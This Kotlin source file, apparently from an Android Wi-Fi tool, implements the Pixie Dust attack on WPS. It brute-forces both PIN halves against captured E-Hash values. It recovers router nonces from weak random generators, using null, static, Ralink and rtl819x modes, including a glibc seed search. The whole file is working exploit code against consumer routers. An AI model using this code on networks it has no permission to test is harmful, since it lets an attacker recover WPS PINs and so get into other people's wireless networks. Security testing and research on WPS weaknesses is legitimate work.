package li.power.app.wifitandroid.dot11.wsc

data class PixieBundle(
    val pke: ByteArray, val pkr: ByteArray, val eHash1: ByteArray, val eHash2: ByteArray,
    val eNonce: ByteArray, val authkey: ByteArray
)
data class PixieResult(val pin: String? = null, val mode: String? = null, val found: Boolean = false, val firstHalf: String? = null)

object Pixie {
    val DEFAULT_MODES = listOf("null", "static", "ralink", "rtl819x")
    private const val RTL_ES1_SPAN = 600
    private const val RTL_ES2_SPAN = 10
    private const val RTL_WINDOW_SEC = 86400L
    private val NULL_PAIR = Pair(ByteArray(WscCrypto.SECRET_NONCE_LEN), ByteArray(WscCrypto.SECRET_NONCE_LEN))

    private class HalfOracle(val bundle: PixieBundle) {
        val emptyPsk = WscCrypto.hmacSha256(bundle.authkey, ByteArray(0)).copyOfRange(0, WscCrypto.PSK_LEN)
        private val pskCache = ArrayList<ByteArray>()
        fun psk(value: Int): ByteArray {
            while (pskCache.size <= value) {
                val half = "%04d".format(pskCache.size).toByteArray(Charsets.US_ASCII)
                pskCache.add(WscCrypto.hmacSha256(bundle.authkey, half).copyOfRange(0, WscCrypto.PSK_LEN))
            }
            return pskCache[value]
        }
        fun matches(secretNonce: ByteArray, psk: ByteArray, expected: ByteArray): Boolean =
            WscCrypto.eOrRHash(bundle.authkey, secretNonce, psk, bundle.pke, bundle.pkr).contentEquals(expected)
    }

    private fun findFirstHalf(o: HalfOracle, eS1: ByteArray): String? {
        if (o.matches(eS1, o.emptyPsk, o.bundle.eHash1)) return ""
        for (v in 0 until 10_000) if (o.matches(eS1, o.psk(v), o.bundle.eHash1)) return "%04d".format(v)
        return null
    }

    private fun findSecondHalf(o: HalfOracle, eS2: ByteArray, first4: String): String? {
        if (o.matches(eS2, o.emptyPsk, o.bundle.eHash2)) return first4
        for (middle in 0 until 1000) {
            val tail = WpsPins.fullPin(first4, "%03d".format(middle)).takeLast(4)
            if (o.matches(eS2, o.psk(tail.toInt()), o.bundle.eHash2)) return first4 + tail
        }
        for (v in 0 until 10_000) {
            val tail = "%04d".format(v)
            if (WscCrypto.pinIsValid(first4 + tail)) continue
            if (o.matches(eS2, o.psk(v), o.bundle.eHash2)) return first4 + tail
        }
        return null
    }

    private fun recoverWithSecretPair(o: HalfOracle, eS1: ByteArray, eS2: ByteArray): String? {
        val first = findFirstHalf(o, eS1) ?: return null
        return findSecondHalf(o, eS2, first)
    }

    private fun defaultRtlWindow(): Pair<Long, Long> {
        val now = System.currentTimeMillis() / 1000
        return Pair(now + RTL_WINDOW_SEC, now - RTL_WINDOW_SEC)
    }

    private fun recoverRtl819x(o: HalfOracle, window: Pair<Long, Long>?): Pair<String?, String?>? {
        val nonce = o.bundle.eNonce
        if (nonce.size != WscCrypto.SECRET_NONCE_LEN) return null
        for (i in intArrayOf(0, 4, 8, 12)) if ((nonce[i].toInt() and 0x80) != 0) return null
        val (start, end) = window ?: defaultRtlWindow()
        val nonceSeed = WpsPrng.findGlibcNonceSeed(nonce, start, end) ?: return null
        var first4: String? = null
        var s1Seed = nonceSeed
        outer@ for (dist in 0..RTL_ES1_SPAN) {
            val candidates = if (dist == 0) listOf(nonceSeed) else listOf(nonceSeed + dist, nonceSeed - dist)
            for (cand in candidates) {
                val found = findFirstHalf(o, WpsPrng.glibcNonce(cand))
                if (found != null) { first4 = found; s1Seed = cand; break@outer }
            }
        }
        if (first4 == null) return null
        for (j in 0 until RTL_ES2_SPAN) {
            val pin = findSecondHalf(o, WpsPrng.glibcNonce(s1Seed + j), first4)
            if (pin != null) return Pair(pin, null)
        }
        return Pair(null, first4)
    }

    fun recoverPin(
        bundle: PixieBundle,
        modes: List<String> = DEFAULT_MODES,
        staticSecrets: List<Pair<ByteArray, ByteArray>> = emptyList(),
        rtlWindow: Pair<Long, Long>? = null
    ): PixieResult {
        val o = HalfOracle(bundle)
        val secrets = if (staticSecrets.isNotEmpty()) staticSecrets else {
            val n = bundle.eNonce
            if (n.isNotEmpty() && n.size == WscCrypto.SECRET_NONCE_LEN) listOf(Pair(n, n)) else emptyList()
        }
        var partial: Pair<String, String>? = null
        for (mode in modes) {
            when (mode.lowercase()) {
                "null" -> recoverWithSecretPair(o, NULL_PAIR.first, NULL_PAIR.second)?.let { return PixieResult(pin = it, mode = mode, found = true) }
                "static" -> {
                    for ((s1, s2) in secrets) {
                        recoverWithSecretPair(o, s1, s2)?.let { return PixieResult(pin = it, mode = mode, found = true) }
                    }
                }
                "ralink" -> {
                    val pairs = WpsPrng.ralinkRecoverPairs(bundle.eNonce)
                    if (pairs != null) {
                        for ((s1, s2) in pairs) {
                            recoverWithSecretPair(o, s1, s2)?.let { return PixieResult(pin = it, mode = mode, found = true) }
                        }
                    }
                }
                "rtl819x" -> {
                    val res = recoverRtl819x(o, rtlWindow)
                    if (res != null) {
                        if (res.first != null) return PixieResult(pin = res.first, mode = mode, found = true)
                        if (res.second != null && partial == null) partial = Pair(res.second!!, mode)
                    }
                }
            }
        }
        if (partial != null) return PixieResult(pin = null, mode = partial.second, found = false, firstHalf = partial.first)
        return PixieResult()
    }
}
